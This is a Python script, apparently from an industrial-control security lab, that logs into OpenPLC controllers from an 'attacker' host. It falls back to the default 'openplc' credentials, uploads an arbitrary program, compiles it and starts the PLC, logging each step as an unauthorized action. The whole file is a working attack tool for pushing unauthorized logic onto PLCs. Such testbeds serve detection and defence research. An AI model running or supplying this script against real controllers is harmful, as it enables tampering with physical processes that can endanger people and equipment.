#!/usr/bin/env python3
"""Program upload to an OpenPLC PLC FROM THE ATTACKER CONTAINER.

Same operation as the authorized EWS upload tool, sent from an unregistered host.
"""
from __future__ import annotations

import argparse
import json
import os
import re
import sys
import time
from datetime import datetime, timezone
from pathlib import Path

import requests

PLC_IP = {"plc1": "172.30.20.11", "plc2": "172.30.20.12", "plc3": "172.30.20.13"}


def trace(**kw) -> None:
    kw = {"ts": datetime.now(timezone.utc).isoformat(timespec="milliseconds")
          .replace("+00:00", "Z"), "poste": "atk", **kw}
    print(json.dumps(kw, ensure_ascii=False), flush=True)


def main() -> None:
    a = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    a.add_argument("plc", choices=PLC_IP)
    a.add_argument("fichier")
    a.add_argument("--nom", required=True)
    a.add_argument("--fichier-envoye", help="nom de fichier transmis à OpenPLC (v3 : neutre)")
    o = a.parse_args()

    base = f"http://{PLC_IP[o.plc]}:8080"
    src = Path(o.fichier)
    s = requests.Session()
    r = s.post(f"{base}/login", timeout=10, data={
        "username": os.environ.get("OPENPLC_USER", "openplc"),
        "password": os.environ.get("OPENPLC_PASSWORD", "openplc")})
    if "logout" not in r.text and "dashboard" not in r.url:
        trace(action="login", cible=o.plc, resultat="echec")
        sys.exit(3)

    t0 = time.monotonic()
    r = s.post(f"{base}/upload-program", timeout=30,
               files={"file": (o.fichier_envoye or src.name, src.read_bytes(), "text/plain")})
    m = re.search(r"value='([0-9]+\.st)' id='prog_file'", r.text)
    if not m:
        trace(action="televersement", cible=o.plc, resultat="echec_upload")
        sys.exit(4)
    st = m.group(1)
    s.post(f"{base}/upload-program-action", timeout=30, data={
        "prog_name": o.nom, "prog_descr": o.nom, "prog_file": st,
        "epoch_time": str(int(time.time()))})
    s.get(f"{base}/compile-program", params={"file": st}, timeout=30)
    logs = ""
    for _ in range(180):
        time.sleep(1)
        logs = s.get(f"{base}/compilation-logs", timeout=30).text
        if "Compilation finished" in logs:
            break
    ok = "Compilation finished successfully" in logs
    if ok:
        s.get(f"{base}/start_plc", timeout=30)
        time.sleep(2)
    trace(action="televersement", cible=o.plc, fichier=src.name, programme=o.nom, st=st,
          ticket=None, source="hote_non_autorise",
          compilation="ok" if ok else "erreur", duration_s=round(time.monotonic() - t0, 1))
    if not ok:
        sys.exit(5)


if __name__ == "__main__":
    main()
